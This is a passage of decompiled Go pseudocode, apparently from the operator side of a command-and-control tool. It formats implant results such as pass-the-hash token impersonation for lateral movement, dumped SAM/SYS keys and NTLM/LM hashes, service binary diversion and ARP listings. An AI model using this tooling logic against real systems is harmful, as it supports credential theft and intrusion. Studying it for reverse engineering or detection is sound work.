                        (((1 - v1587) >> 63) & 0x10uLL) + v3408._0,
                        v3408._1 - 1LL,
                        v1587 - 1,
                        &unk_910A68,
                        1);
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sChangeTime;
              v1589 = runtime.convTstring(v3170._0, v3170._1);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1589;
              v3171 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
              v3172 = runtime.concatstring2(0, v2265, v2013, v3171._0, v3171._1);
              v1744 = (const char *)v3172._0;
              a2 = v3172._1;
              goto LABEL_2098;
            default:
              break;
          }
        }
        v3409 = strings.Split(*(_QWORD *)(v2086 + v2176), *(_QWORD *)(v2086 + v2176 + 8), &unk_84BFBA, 1);
        v2232 = (_QWORD *)v3409._0;
        if ( (__int64)v3409._1 >= 4 )
        {
          v2358 = 0;
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &off_911010;
          v1595 = runtime.convTstring(*(_QWORD *)v3409._0, *(_QWORD *)(v3409._0 + 8LL));
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v1595;
          v3186 = fmt.Sprintf("[+] %-18s: %s\n", 14, &v2357, 2, 2);
          v3187 = runtime.concatstring2(0, v2265, v2013, v3186._0, v3186._1);
          v2265 = (const char *)v3187._0;
          v2013 = v3187._1;
          v2358 = 0;
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sModuleName;
          v1596 = runtime.convTstring(v2232[2], v2232[3]);
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v1596;
          v3188 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
          v3189 = runtime.concatstring2(0, v2265, v2013, v3188._0, v3188._1);
          v2265 = (const char *)v3189._0;
          v2013 = v3189._1;
          v2358 = 0;
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sCompanyName;
          v1597 = runtime.convTstring(v2232[4], v2232[5]);
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v1597;
          v3190 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
          v3191 = runtime.concatstring2(0, v2265, v2013, v3190._0, v3190._1);
          v2265 = (const char *)v3191._0;
          v2013 = v3191._1;
          v2358 = 0;
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sDescription_0;
          v1598 = runtime.convTstring(v2232[6], v2232[7]);
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v1598;
          v3192 = fmt.Sprintf("  - %-18s: %s\n\n", 15, &v2357, 2, 2);
          v3193 = runtime.concatstring2(0, v2265, v2013, v3192._0, v3192._1);
          v1744 = (const char *)v3193._0;
          a2 = v3193._1;
        }
        else if ( (__int64)v3409._1 >= 2 )
        {
          v2358 = 0;
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sCompanyName;
          v1593 = runtime.convTstring(*(_QWORD *)v3409._0, *(_QWORD *)(v3409._0 + 8LL));
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v1593;
          v3182 = fmt.Sprintf("[+] %-18s: %s\n", 14, &v2357, 2, 2);
          v3183 = runtime.concatstring2(0, v2265, v2013, v3182._0, v3182._1);
          v2265 = (const char *)v3183._0;
          v2013 = v3183._1;
          v2358 = 0;
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sDescription_0;
          v1594 = runtime.convTstring(v2232[2], v2232[3]);
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v1594;
          v3184 = fmt.Sprintf("  - %-18s: %s\n\n", 15, &v2357, 2, 2);
          v3185 = runtime.concatstring2(0, v2265, v2013, v3184._0, v3184._1);
          v1744 = (const char *)v3185._0;
          a2 = v3185._1;
        }
        else
        {
          a2 = v2013;
          v1744 = v2265;
        }
LABEL_2098:
        k = v1956 + 1;
        ii = v1883;
        v114 = v2176;
      }
    case 15149LL:
      if ( a7 == 0 )
        goto LABEL_1046;
      v3406 = strings.Split(a6, a7, &unk_910A68, 1);
      LODWORD(a2) = v3406._1;
      if ( v3406._1 == 0 || *(_QWORD *)(v3406._0 + 8LL) != 2 )
        goto LABEL_1046;
      a8 = *(_BYTE **)v3406._0;
      if ( **(_WORD **)v3406._0 == 16705 )
      {
        if ( v3406._1 <= 1u )
          runtime.panicIndex(1, v3406._1, 1);
        v2354 = runtime.concatstring3(
                  0,
                  "[*] Process created with PTH token: ",
                  36,
                  *(_QWORD *)(v3406._0 + 16LL),
                  *(_QWORD *)(v3406._0 + 24LL),
                  ". You can grab the token from this process for lateral movement.",
                  64);
        runtime.deferreturn(v2354._0, v2354._1, v115, v116, v117, v118, v119, v120, v121);
        result._1 = v2354._1;
        result._0 = v2354._0;
      }
      else
      {
        if ( *(_WORD *)a8 != 16961 )
          goto LABEL_1046;
        if ( v3406._1 <= 1u )
          runtime.panicIndex(1, v3406._1, 1);
        v2354 = runtime.concatstring3(
                  0,
                  "[*] Impersonated PTH token from PID: ",
                  37,
                  *(_QWORD *)(v3406._0 + 16LL),
                  *(_QWORD *)(v3406._0 + 24LL),
                  ". This token is now active and also stored in token vault.",
                  58);
        runtime.deferreturn(v2354._0, v2354._1, v122, v123, v124, v125, v126, v127, v128);
        result._1 = v2354._1;
        result._0 = v2354._0;
      }
      return result;
    case 15266LL:
      if ( a7 <= 1 )
        goto LABEL_1046;
      v3403 = strings.Split(a6, a7, unk_90EFF0, 1);
      v1802 = v3403._0;
      a2 = v3403._1;
      if ( (__int64)v3403._1 < 2 )
      {
        v165 = 0;
        ii = 0;
LABEL_2072:
        if ( v165 > 1 )
        {
          v2354._0 = ii;
          v2354._1 = v165;
          runtime.deferreturn(v165, a2, ii, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        }
        goto LABEL_1046;
      }
      v2171 = v3403._0;
      v1879 = v3403._1;
      v163 = 0;
      v164 = 0;
      k = nullptr;
      while ( 1 )
      {
        if ( a2 <= v163 )
        {
          v165 = v164;
          ii = (__int64)k;
          goto LABEL_2072;
        }
        v2009 = v164;
        v2261 = k;
        v1953 = v163;
        v3404 = strings.Split(*(_QWORD *)(16 * v163 + v1802), *(_QWORD *)(16 * v163 + v1802 + 8), &unk_910A68, 1);
        if ( (__int64)v3404._1 < 2 )
        {
          v1787 = v2009;
          v1786 = v2261;
        }
        else
        {
          a7 = *(_QWORD *)(v3404._0 + 8LL);
          a6 = *(_QWORD *)v3404._0;
          if ( a7 == 2 )
          {
            if ( *(_WORD *)a6 == 16705 )
            {
              v3163 = runtime.concatstring4(
                        0,
                        v2261,
                        v2009,
                        "[*] SYS key: ",
                        13,
                        *(_QWORD *)(v3404._0 + 16LL),
                        *(_QWORD *)(v3404._0 + 24LL),
                        unk_90EFF0,
                        1);
              v1786 = (const char *)v3163._0;
              v1787 = v3163._1;
              goto LABEL_2074;
            }
            if ( *(_WORD *)a6 == 16961 )
            {
              v3162 = runtime.concatstring4(
                        0,
                        v2261,
                        v2009,
                        "[+] SAM key: ",
                        13,
                        *(_QWORD *)(v3404._0 + 16LL),
                        *(_QWORD *)(v3404._0 + 24LL),
                        unk_90EFF0,
                        1);
              v1786 = (const char *)v3162._0;
              v1787 = v3162._1;
              goto LABEL_2074;
            }
          }
          if ( (__int64)v3404._1 >= 3 )
          {
            v2332 = v3404._0;
            v3164 = runtime.concatstring4(0, v2261, v2009, "[+] User: ", 10, a6, a7, &unk_910A68, 1);
            v1788 = v3164._0;
            v1789 = v3164._1;
            v1585 = v2332;
            if ( *(_QWORD *)(v2332 + 24) == 2 )
            {
              v1586 = *(_WORD **)(v2332 + 16);
              switch ( *v1586 )
              {
                case 0x3131:
                  v3168 = runtime.concatstring2(0, v3164._0, v3164._1, "[ntlm - old]\n", 13);
                  v1788 = v3168._0;
                  v1789 = v3168._1;
                  v1585 = v2332;
                  break;
                case 0x3231:
                  v3167 = runtime.concatstring2(0, v3164._0, v3164._1, "[NTLM - ACTIVE]\n", 16);
                  v1788 = v3167._0;
                  v1789 = v3167._1;
                  v1585 = v2332;
                  break;
                case 0x3331:
                  v3166 = runtime.concatstring2(0, v3164._0, v3164._1, "[lm - old]\n", 11);
                  v1788 = v3166._0;
                  v1789 = v3166._1;
                  v1585 = v2332;
                  break;
                case 0x3431:
                  v3165 = runtime.concatstring2(0, v3164._0, v3164._1, "[LM - ACTIVE]\n", 14);
                  v1788 = v3165._0;
                  v1789 = v3165._1;
                  v1585 = v2332;
                  break;
                default:
                  break;
              }
            }
            v3169 = runtime.concatstring4(
                      0,
                      v1788,
                      v1789,
                      "  - Hash: ",
                      10,
                      *(_QWORD *)(v1585 + 32),
                      *(_QWORD *)(v1585 + 40),
                      &unk_84C015,
                      2);
            v1786 = (const char *)v3169._0;
            v1787 = v3169._1;
          }
          else
          {
            v1787 = v2009;
            v1786 = v2261;
          }
        }
LABEL_2074:
        v163 = v1953 + 1;
        v164 = v1787;
        k = v1786;
        v1802 = v2171;
        a2 = v1879;
      }
    case 15931LL:
      if ( a7 > 1 )
      {
        v3402 = strings.Split(a6, a7, unk_90EFF0, 1);
        LODWORD(a2) = v3402._1;
        if ( (__int64)v3402._1 >= 2 )
        {
          v2193 = v3402._0;
          v2466 = runtime.concatstring4(
                    0,
                    "[*] Service Diverted:\n",
                    22,
                    "[+] Original service binary path: ",
                    34,
                    *(_QWORD *)v3402._0,
                    *(_QWORD *)(v3402._0 + 8LL),
                    unk_90EFF0,
                    1);
          v2467 = runtime.concatstring4(
                    0,
                    v2466._0,
                    v2466._1,
                    "[+] New service binary path: ",
                    29,
                    *(_QWORD *)(v2193 + 16),
                    *(_QWORD *)(v2193 + 24),
                    unk_90EFF0,
                    1);
          v2468 = runtime.concatstring2(0, v2467._0, v2467._1, "[+] Service started with new service binary path\n", 49);
          v2354 = runtime.concatstring2(0, v2468._0, v2468._1, "[+] Original service binary path restored\n", 42);
          runtime.deferreturn(v2354._0, v2354._1, v166, v167, v168, v169, v170, v171, v172);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        }
      }
      goto LABEL_1046;
    case 16120LL:
      if ( a7 == 0 )
        goto LABEL_1046;
      `sync.(*Mutex).Lock`(&stru_B898E8);
      v3399 = strings.Split(v2396, v2398, unk_90EFF0, 1);
      if ( v3399._1 == 0 )
        runtime.panicIndex(0, 0, 0);
      v2130 = *(_QWORD *)v3399._0;
      v1850 = *(_QWORD *)(v3399._0 + 8LL);
      memset(v2372, 0, sizeof(v2372));
      runtime.mapiterinit(&`RTYPE_map[string]map[string]*github.com/gorilla/websocket.Conn`, qword_B590D8, v2372);
      while ( 1 )
      {
        if ( v2372[0] == 0 )
          goto LABEL_1424;
        v1571 = *(_QWORD *)(v2372[0] + 8LL);
        if ( v1571 == v1850 )
        {
          v2336 = *(_QWORD *)v2372[1];
          if ( (unsigned __int8)runtime.memequal(*(_QWORD *)v2372[0], v2130, v1571) != 0
            && runtime.mapaccess2_faststr(&`RTYPE_map[string]*github.com/gorilla/websocket.Conn`, v2336, v2392, v2394)._1 != 0 )
          {
            v3400 = strings.Split(v2396, v2398, unk_90EFF0, 1);
            if ( v3400._1 == 0 )
              runtime.panicSliceB(1, 0);
            strings.Join((((1 - v1572) >> 63) & 0x10) + v3400._0, v3400._1 - 1LL, v1572 - 1, unk_90EFF0, 1);
            v3450 = runtime.stringtoslicebyte(0);
            v2349 = v3450._0;
            v2086 = v3450._1;
            len = v3450._2;
            v1573 = (_QWORD *)runtime.mapaccess1_faststr(
                                &`RTYPE_map[string]*github.com/gorilla/websocket.Conn`,
                                v2336,
                                v2392,
                                v2394);
            v1574 = `github.com/gorilla/websocket.(*Conn).WriteMessage`(*v1573, 1, v2349, v2086, len);
            if ( v1574 != 0 )
              break;
          }
        }
        runtime.mapiternext(v2372);
      }
      v2305 = v1575;
      v2050 = v1574;
      `sync.(*Mutex).Unlock`(&stru_B898E8);
      v3401 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v2050 + 24))(v2305);
      v3160 = runtime.concatstring2(0, "File Explorer connection dropped: ", 34, v3401._0, v3401._1);
      v2086 = v3160._1;
      str = (uint8 *)v3160._0;
      v2412 = (`struct { F uintptr; .autotmp_601 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_601 string }`);
      v2412->.F = (uintptr)main.process_badger_output.func14;
      v2412->.autotmp_601.len = v2086;
      if ( dword_B89DB0 != 0 )
      {
        v1577 = runtime.gcWriteBarrier1();
        v1576 = str;
        *v1577 = str;
      }
      else
      {
        v1576 = str;
      }
      v2412->.autotmp_601.str = v1576;
      runtime.newproc(v2412);
      v1578 = (`*github.com/gorilla/websocket.Conn` *)runtime.mapaccess1_faststr(
                                                        &`RTYPE_map[string]*github.com/gorilla/websocket.Conn`,
                                                        v2336,
                                                        v2392,
                                                        v2394);
      v3161 = `github.com/gorilla/websocket.(*Conn).Close`(*v1578);
      v2354._0 = "ignore";
      v2354._1 = 6;
      runtime.deferreturn(v3161.tab, v3161.data, (unsigned int)"ignore", v1579, v1580, v1581, v1582, v1583, v1584);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 16341LL:
      if ( a7 <= 1 )
        goto LABEL_1046;
      v3397 = strings.Split(a6, a7, unk_90EFF0, 1);
      v1917 = v3397._1;
      v2224 = v3397._0;
      *(_QWORD *)&v2359 = &RTYPE_string;
      *((_QWORD *)&v2359 + 1) = &sIpAddress;
      *(_QWORD *)&v2360 = &RTYPE_string;
      *((_QWORD *)&v2360 + 1) = &off_910F80;
      *(_QWORD *)&v2361 = &RTYPE_string;
      *((_QWORD *)&v2361 + 1) = &off_910E90;
      v2469 = fmt.Sprintf("%-19s%-24s%s", 12, &v2359, 3, 3);
      v2470 = runtime.concatstring3(
                0,
                "[*] Arp Information:\n\n",
                22,
                v2469._0,
                v2469._1,
                "\n====================================================\n",
                54);
      v1744 = (const char *)v2470._0;
      a2 = v2470._1;
      for ( ii = 0; v1917 > ii; ii = v1982 + 1 )
      {
        v2044 = a2;
        v2296 = v1744;
        v1982 = ii;
        v3398 = strings.Split(*(_QWORD *)(16 * ii + v2224), *(_QWORD *)(16 * ii + v2224 + 8), &unk_910A68, 1);
        v2334 = v3398._0;
        switch ( v3398._1 )
        {
          case 3LL:
            if ( *(_QWORD *)(v3398._0 + 40LL) == 1 )
            {
              v1565 = *(_BYTE **)(v3398._0 + 32LL);
              switch ( *v1565 )
              {
                case '1':
                  v1566 = 5;
                  v1567 = "Other<F1>;<F2>;<F3>;<F4>;<F5>;<F6>;<F7>;<F8>;<F9>;";
                  break;
                case '2':
                  v1566 = 7;
                  v1567 = "Invalid";
                  break;
                case '3':
                  v1566 = 7;
                  v1567 = "Dynamic";
                  break;
                case '4':
                  v1566 = 6;
                  v1567 = "Static";
                  break;
                default:
                  v1566 = 0;
                  v1567 = nullptr;
                  break;
              }
            }
            else
            {
              v1566 = 0;
              v1567 = nullptr;
            }
            v2080 = v1566;
            v2342 = v1567;
            v2359 = 0;
            v2360 = 0;
            v2361 = 0;
            v1568 = runtime.convTstring(*(_QWORD *)v3398._0, *(_QWORD *)(v3398._0 + 8LL));
            *(_QWORD *)&v2359 = &RTYPE_string;
            *((_QWORD *)&v2359 + 1) = v1568;
            v1569 = runtime.convTstring(*(_QWORD *)(v2334 + 16), *(_QWORD *)(v2334 + 24));
            *(_QWORD *)&v2360 = &RTYPE_string;
            *((_QWORD *)&v2360 + 1) = v1569;
            v1570 = runtime.convTstring(v2342, v2080);
            *(_QWORD *)&v2361 = &RTYPE_string;
            *((_QWORD *)&v2361 + 1) = v1570;
            v3158 = fmt.Sprintf("%-19s%-24s%s\n", 13, &v2359, 3, 3);
            v3159 = runtime.concatstring2(0, v2296, v2044, v3158._0, v3158._1);
            v1744 = (const char *)v3159._0;
            a2 = v3159._1;
            break;
          case 2LL:
            v2357 = 0;
            v2358 = 0;
            v1563 = runtime.convTstring(*(_QWORD *)v3398._0, *(_QWORD *)(v3398._0 + 8LL));
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = v1563;
            v1564 = runtime.convTstring(*(_QWORD *)(v2334 + 16), *(_QWORD *)(v2334 + 24));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v1564;
            v3156 = fmt.Sprintf("%-19s%-24s\n", 11, &v2357, 2, 2);
            v3157 = runtime.concatstring2(0, v2296, v2044, v3156._0, v3156._1);
            v1744 = (const char *)v3157._0;
            a2 = v3157._1;
            break;
          case 1LL:
            v2355 = 0;
            v1562 = runtime.convTstring(*(_QWORD *)v3398._0, *(_QWORD *)(v3398._0 + 8LL));
            *(_QWORD *)&v2355 = &RTYPE_string;
            *((_QWORD *)&v2355 + 1) = v1562;
            v3154 = fmt.Sprintf("%-19s\n", 6, &v2355, 1, 1);
            v3155 = runtime.concatstring2(0, v2296, v2044, v3154._0, v3154._1);
            v1744 = (const char *)v3155._0;
            a2 = v3155._1;
            break;
          default:
            a2 = v2044;
            v1744 = v2296;
            break;
        }
      }
      goto LABEL_1277;
    default:
LABEL_1032:
      v2354 = 0;
      runtime.deferreturn(a1, a2, ii, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
  }
}
